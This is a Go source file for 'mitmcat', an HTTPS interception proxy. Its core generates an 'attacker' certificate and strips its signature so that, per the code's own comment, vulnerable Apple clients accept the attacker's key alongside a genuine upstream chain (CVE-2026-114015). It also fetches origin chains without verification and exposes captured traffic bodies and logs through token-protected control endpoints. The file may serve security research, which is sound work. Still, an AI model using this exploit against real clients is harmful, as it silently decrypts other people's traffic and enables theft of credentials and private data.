package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/subtle"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/asn1"
	"errors"
	"fmt"
	"io"
	"log"
	"math/big"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"time"
)

// malformedLeaf implements the CVE-2026-114015 certificate trick (the same
// CVE used by mitmproxy's --boringfail, PR #8731): keep only the TBSCertificate
// inside the outer SEQUENCE, dropping signatureAlgorithm and signatureValue.
// Apple's SecCertificate rejects the malformed leaf and vulnerable clients
// skip it, while BoringSSL extracts the attacker public key from it and the
// genuine upstream chain that follows is validated by Security.framework.

func generateAttacker() (tls.Certificate, error) {
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return tls.Certificate{}, err
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "mitmcat attacker"},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(365 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return tls.Certificate{}, err
	}
	leaf, err := malformedLeaf(der)
	if err != nil {
		return tls.Certificate{}, err
	}
	return tls.Certificate{
		Certificate: [][]byte{leaf},
		PrivateKey:  key,
	}, nil
}

func malformedLeaf(certDER []byte) ([]byte, error) {
	var outer asn1.RawValue
	rest, err := asn1.Unmarshal(certDER, &outer)
	if err != nil {
		return nil, err
	}
	if len(rest) != 0 || outer.Class != 0 || outer.Tag != 16 || !outer.IsCompound {
		return nil, errors.New("unexpected certificate DER")
	}
	var tbs asn1.RawValue
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	if tbs.Class != 0 || tbs.Tag != 16 || !tbs.IsCompound {
		return nil, errors.New("first certificate field is not TBSCertificate")
	}
	out := []byte{0x30}
	out = append(out, derLength(len(tbs.FullBytes))...)
	out = append(out, tbs.FullBytes...)
	return out, nil
}

func derLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var raw []byte
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x)}, raw...)
	}
	return append([]byte{byte(0x80 | len(raw))}, raw...)
}

type chainEntry struct {
	chain   [][]byte
	err     error
	fetched time.Time
}

type chainCall struct {
	done  chan struct{}
	chain [][]byte
	err   error
}

type chainCache struct {
	mu       sync.Mutex
	entries  map[string]chainEntry
	inflight map[string]*chainCall
	ttl      time.Duration
	negTTL   time.Duration
}

func newChainCache() *chainCache {
	return &chainCache{
		entries:  make(map[string]chainEntry),
		inflight: make(map[string]*chainCall),
		ttl:      6 * time.Hour,
		negTTL:   30 * time.Second,
	}
}

func (c *chainCache) get(host, port string) ([][]byte, error) {
	key := normalizeHost(host) + ":" + port
	c.mu.Lock()
	if e, ok := c.entries[key]; ok {
		maxAge := c.ttl
		if e.err != nil {
			maxAge = c.negTTL
		}
		if time.Since(e.fetched) < maxAge {
			c.mu.Unlock()
			return e.chain, e.err
		}
	}
	if call, ok := c.inflight[key]; ok {
		c.mu.Unlock()
		<-call.done
		return call.chain, call.err
	}
	call := &chainCall{done: make(chan struct{})}
	c.inflight[key] = call
	c.mu.Unlock()

	chain, err := fetchChain(host, port)

	c.mu.Lock()
	call.chain = chain
	call.err = err
	if len(c.entries) >= 256 {
		var oldestKey string
		var oldestTime time.Time
		for k, v := range c.entries {
			if oldestKey == "" || v.fetched.Before(oldestTime) {
				oldestKey = k
				oldestTime = v.fetched
			}
		}
		delete(c.entries, oldestKey)
	}
	c.entries[key] = chainEntry{chain: chain, err: err, fetched: time.Now()}
	delete(c.inflight, key)
	close(call.done)
	c.mu.Unlock()

	if err == nil {
		logf("fetched %d certificate(s) for %s:%s", len(chain), host, port)
	}
	return chain, err
}

// peek returns an already fetched chain without going to the network.
func (c *chainCache) peek(host, port string) [][]byte {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.entries[normalizeHost(host)+":"+port].chain
}

func fetchChain(host, port string) ([][]byte, error) {
	dialer := &net.Dialer{Timeout: 8 * time.Second}
	serverName := host
	if net.ParseIP(host) != nil {
		serverName = ""
	}
	cfg := &tls.Config{
		ServerName:         serverName,
		InsecureSkipVerify: true,
		NextProtos:         []string{"http/1.1"},
		MinVersion:         tls.VersionTLS12,
	}
	conn, err := tls.DialWithDialer(dialer, "tcp", net.JoinHostPort(host, port), cfg)
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	peers := conn.ConnectionState().PeerCertificates
	if len(peers) == 0 {
		return nil, errors.New("origin sent no certificates")
	}
	chain := make([][]byte, len(peers))
	for i, cert := range peers {
		chain[i] = append([]byte(nil), cert.Raw...)
	}
	return chain, nil
}

type prefixConn struct {
	net.Conn
	prefix []byte
}

func (c *prefixConn) Read(p []byte) (int, error) {
	if len(c.prefix) > 0 {
		n := copy(p, c.prefix)
		c.prefix = c.prefix[n:]
		return n, nil
	}
	return c.Conn.Read(p)
}

type chanListener struct {
	conns  chan net.Conn
	addr   net.Addr
	closed chan struct{}
	once   sync.Once
}

func newChanListener(addr net.Addr) *chanListener {
	return &chanListener{conns: make(chan net.Conn), addr: addr, closed: make(chan struct{})}
}

func (l *chanListener) Accept() (net.Conn, error) {
	select {
	case c := <-l.conns:
		return c, nil
	case <-l.closed:
		return nil, net.ErrClosed
	}
}

func (l *chanListener) Close() error {
	l.once.Do(func() { close(l.closed) })
	return nil
}

func (l *chanListener) Addr() net.Addr { return l.addr }

type proxy struct {
	attacker tls.Certificate
	chains   *chainCache
	ca       *localCA
	policy   *tlsPolicy
	// transport prefers HTTP/2 upstream; upgrades need HTTP/1.1 connections.
	transport        *http.Transport
	upgradeTransport *http.Transport
	httpSrv          *http.Server
	chanL            *chanListener

	// Tunnels and upgraded connections, which http.Server does not track.
	rawMu    sync.Mutex
	rawConns map[net.Conn]struct{}
}

func (p *proxy) trackRaw(c net.Conn) (release func()) {
	p.rawMu.Lock()
	p.rawConns[c] = struct{}{}
	p.rawMu.Unlock()
	return func() {
		p.rawMu.Lock()
		delete(p.rawConns, c)
		p.rawMu.Unlock()
	}
}

func (p *proxy) closeRaw() {
	p.rawMu.Lock()
	defer p.rawMu.Unlock()
	for c := range p.rawConns {
		_ = c.Close()
	}
}

var (
	controlTokenMu sync.RWMutex
	controlToken   string
)

func setControlToken(token string) {
	controlTokenMu.Lock()
	controlToken = strings.TrimSpace(token)
	controlTokenMu.Unlock()
}

func getControlToken() string {
	controlTokenMu.RLock()
	tok := controlToken
	controlTokenMu.RUnlock()
	return tok
}

func isLoopbackHost(rawHost string) bool {
	h := normalizeHost(hostOnly(rawHost))
	return h == "127.0.0.1" || h == "localhost" || h == "::1"
}

type logWriter struct{}

func (logWriter) Write(p []byte) (int, error) {
	msg := strings.TrimSpace(string(p))
	if msg != "" {
		logf("http.Server: %s", msg)
	}
	return len(p), nil
}

var (
	dataDirMu sync.Mutex
	dataDir   string
)

// setDataDir selects where the local CA is kept.
func setDataDir(dir string) {
	dataDirMu.Lock()
	dataDir = dir
	dataDirMu.Unlock()
}

func newTransport(allowHTTP2 bool) *http.Transport {
	dialer := &net.Dialer{Timeout: 10 * time.Second, KeepAlive: 30 * time.Second}
	tr := &http.Transport{
		Proxy:                 nil,
		DialContext:           dialer.DialContext,
		ForceAttemptHTTP2:     allowHTTP2,
		MaxIdleConns:          24,
		MaxIdleConnsPerHost:   4,
		IdleConnTimeout:       30 * time.Second,
		TLSHandshakeTimeout:   10 * time.Second,
		ResponseHeaderTimeout: 30 * time.Second,
		ExpectContinueTimeout: 1 * time.Second,
		// Relay the client's own Accept-Encoding. Otherwise Go adds gzip and
		// silently rewrites the response it hands back.
		DisableCompression: true,
		TLSClientConfig:    &tls.Config{MinVersion: tls.VersionTLS12},
	}
	if !allowHTTP2 {
		tr.TLSClientConfig.NextProtos = []string{"http/1.1"}
		tr.TLSNextProto = map[string]func(string, *tls.Conn) http.RoundTripper{}
	}
	return tr
}

func newProxy() (*proxy, error) {
	attacker, err := generateAttacker()
	if err != nil {
		return nil, err
	}
	dataDirMu.Lock()
	dir := dataDir
	dataDirMu.Unlock()
	ca, err := loadOrCreateCA(dir)
	if err != nil {
		logf("cannot store the CA in %q: %v; using a temporary one", dir, err)
		if ca, err = generateCA(); err != nil {
			return nil, err
		}
	}
	p := &proxy{
		attacker:         attacker,
		chains:           newChainCache(),
		ca:               ca,
		policy:           newTLSPolicy(),
		transport:        newTransport(true),
		upgradeTransport: newTransport(false),
		rawConns:         make(map[net.Conn]struct{}),
	}
	p.chanL = newChanListener(nil)
	p.httpSrv = &http.Server{
		Handler:           http.HandlerFunc(p.serveHTTP),
		ReadHeaderTimeout: 15 * time.Second,
		IdleTimeout:       60 * time.Second,
		ErrorLog:          log.New(logWriter{}, "", 0),
		ConnContext: func(ctx context.Context, c net.Conn) context.Context {
			if mc, ok := c.(*mitmTrackConn); ok {
				return context.WithValue(ctx, mitmConnKey{}, mc)
			}
			return ctx
		},
	}
	return p, nil
}

type mitmInstance struct {
	proxy *proxy
	ln    net.Listener
	done  chan struct{}
}

var (
	serverMu     sync.Mutex
	activeServer *mitmInstance
)

func startMitm(port int) error {
	stopMitm()
	p, err := newProxy()
	if err != nil {
		return err
	}
	ln, err := net.Listen("tcp4", fmt.Sprintf("127.0.0.1:%d", port))
	if err != nil {
		return err
	}
	p.chanL.addr = ln.Addr()
	inst := &mitmInstance{proxy: p, ln: ln, done: make(chan struct{})}
	serverMu.Lock()
	activeServer = inst
	serverMu.Unlock()
	go func() {
		p.serve(ln)
		close(inst.done)
	}()
	return nil
}

func stopMitm() {
	serverMu.Lock()
	inst := activeServer
	activeServer = nil
	serverMu.Unlock()
	if inst == nil {
		return
	}
	_ = inst.ln.Close()
	_ = inst.proxy.chanL.Close()
	_ = inst.proxy.httpSrv.Close()
	inst.proxy.closeRaw()
	inst.proxy.transport.CloseIdleConnections()
	inst.proxy.upgradeTransport.CloseIdleConnections()
	<-inst.done
}

func (p *proxy) serve(ln net.Listener) {
	go func() {
		if err := p.httpSrv.Serve(p.chanL); err != nil && !errors.Is(err, http.ErrServerClosed) {
			logf("http server: %v", err)
		}
	}()
	for {
		conn, err := ln.Accept()
		if err != nil {
			if errors.Is(err, net.ErrClosed) {
				return
			}
			logf("accept: %v", err)
			time.Sleep(50 * time.Millisecond) // e.g. out of descriptors; do not spin
			continue
		}
		go p.handleClient(conn)
	}
}

func normalizeHost(h string) string {
	return strings.ToLower(strings.TrimSuffix(strings.TrimSpace(h), "."))
}

func hostOnly(h string) string {
	h = strings.TrimSpace(h)
	if host, _, err := net.SplitHostPort(h); err == nil {
		return host
	}
	return strings.Trim(h, "[]")
}

func splitTarget(target string) (string, string, error) {
	if host, port, err := net.SplitHostPort(target); err == nil {
		if host == "" {
			return "", "", errors.New("empty host")
		}
		if port == "" {
			port = "443"
		}
		return host, port, nil
	}
	host := strings.Trim(target, "[]")
	if host == "" {
		return "", "", errors.New("empty host")
	}
	return host, "443", nil
}

func (p *proxy) handleClient(conn net.Conn) {
	br := bufio.NewReader(conn)
	_ = conn.SetDeadline(time.Now().Add(60 * time.Second))
	reqLine, err := br.ReadString('\n')
	if err != nil {
		_ = conn.Close()
		return
	}
	fields := strings.Fields(reqLine)
	if len(fields) < 2 {
		_ = conn.Close()
		return
	}
	if strings.EqualFold(fields[0], "CONNECT") {
		// Only the User-Agent matters: it tells client apps apart.
		userAgent := ""
		for {
			line, err := br.ReadString('\n')
			if err != nil {
				_ = conn.Close()
				return
			}
			if strings.TrimSpace(line) == "" {
				break
			}
			if name, value, ok := strings.Cut(line, ":"); ok && strings.EqualFold(strings.TrimSpace(name), "User-Agent") {
				userAgent = strings.TrimSpace(value)
			}
		}
		host, port, err := splitTarget(fields[1])
		if err != nil {
			_, _ = io.WriteString(conn, "HTTP/1.1 400 Bad Request\r\nConnection: close\r\n\r\n")
			_ = conn.Close()
			return
		}
		host = normalizeHost(host)
		p.handleConnect(conn, br, host, port, userAgent)
		return
	}

	// Non-CONNECT proxy request: reconstruct the raw HTTP request and hand it
	// to the shared http.Server so keep-alive and chunked bodies work.
	var raw bytes.Buffer
	raw.WriteString(reqLine)
	for {
		line, err := br.ReadString('\n')
		if err != nil {
			_ = conn.Close()
			return
		}
		raw.WriteString(line)
		if strings.TrimSpace(line) == "" {
			break
		}
	}
	if n := br.Buffered(); n > 0 {
		buf := make([]byte, n)
		_, _ = io.ReadFull(br, buf)
		raw.Write(buf)
	}
	_ = conn.SetDeadline(time.Time{})
	wrapped := &prefixConn{Conn: conn, prefix: raw.Bytes()}
	select {
	case p.chanL.conns <- wrapped:
	case <-p.chanL.closed:
		_ = wrapped.Close()
	}
}

var hopHeaders = []string{
	"Connection",
	"Proxy-Connection",
	"Keep-Alive",
	"Proxy-Authenticate",
	"Proxy-Authorization",
	"Te",
	"Trailer",
	"Transfer-Encoding",
	"Upgrade",
}

func removeHopHeaders(h http.Header) {
	for _, v := range h.Values("Connection") {
		for _, f := range strings.Split(v, ",") {
			if name := strings.TrimSpace(f); name != "" {
				h.Del(name)
			}
		}
	}
	for _, k := range hopHeaders {
		h.Del(k)
	}
}

func copyHeader(dst, src http.Header) {
	for k, vv := range src {
		for _, v := range vv {
			dst.Add(k, v)
		}
	}
}

func cloneHeader(h http.Header) map[string][]string {
	out := make(map[string][]string, len(h))
	for k, vv := range h {
		cp := make([]string, len(vv))
		copy(cp, vv)
		out[k] = cp
	}
	return out
}

func bodyAllowedForStatus(status int, method string) bool {
	if method == http.MethodHead {
		return false
	}
	switch {
	case status >= 100 && status <= 199:
		return false
	case status == http.StatusNoContent:
		return false
	case status == http.StatusNotModified:
		return false
	default:
		return true
	}
}

// bodyChunkReply prefixes a body chunk with 1, or returns a lone 0 when there is
// no such body, so that "empty" and "missing" survive every transport.
func bodyChunkReply(id int64, part string, offset int64) []byte {
	data, err := captures.bodyChunk(id, part, offset)
	if err != nil {
		return []byte{0}
	}
	return append([]byte{1}, data...)
}

func (p *proxy) handleControlRequest(w http.ResponseWriter, r *http.Request) {
	if r.URL.Path == "/__mitmcat__/ca.der" {
		// Public by nature, and the companion dylib in another app needs it.
		w.Header().Set("Cache-Control", "no-store")
		w.Header().Set("Content-Type", "application/x-x509-ca-cert")
		_, _ = w.Write(p.ca.cert.Raw)
		return
	}
	tok := getControlToken()
	provided := r.Header.Get("X-MitmCat-Token")
	if len(tok) < 16 || subtle.ConstantTimeCompare([]byte(provided), []byte(tok)) != 1 {
		http.Error(w, "forbidden", http.StatusForbidden)
		return
	}
	w.Header().Set("Cache-Control", "no-store")
	switch r.URL.Path {
	case "/__mitmcat__/captures":
		afterID, _ := strconv.ParseInt(r.URL.Query().Get("after"), 10, 64)
		w.Header().Set("Content-Type", "application/json; charset=utf-8")
		_, _ = io.WriteString(w, capturesSinceJSON(afterID))
	case "/__mitmcat__/body":
		q := r.URL.Query()
		id, _ := strconv.ParseInt(q.Get("id"), 10, 64)
		offset, _ := strconv.ParseInt(q.Get("offset"), 10, 64)
		w.Header().Set("Content-Type", "application/octet-stream")
		_, _ = w.Write(bodyChunkReply(id, q.Get("part"), offset))
	case "/__mitmcat__/ca":
		w.Header().Set("Content-Type", "application/x-pem-file")
		_, _ = io.WriteString(w, p.ca.certPEM())
	case "/__mitmcat__/captures/clear":
		captures.clear()
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		_, _ = io.WriteString(w, "ok")
	case "/__mitmcat__/log":
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		_, _ = io.WriteString(w, readLogTail(64*1024))
	case "/__mitmcat__/log/clear":
		clearLog()
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		_, _ = io.WriteString(w, "ok")
	case "/__mitmcat__/ping":
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		_, _ = io.WriteString(w, "ok")
	default:
		http.NotFound(w, r)
	}
}
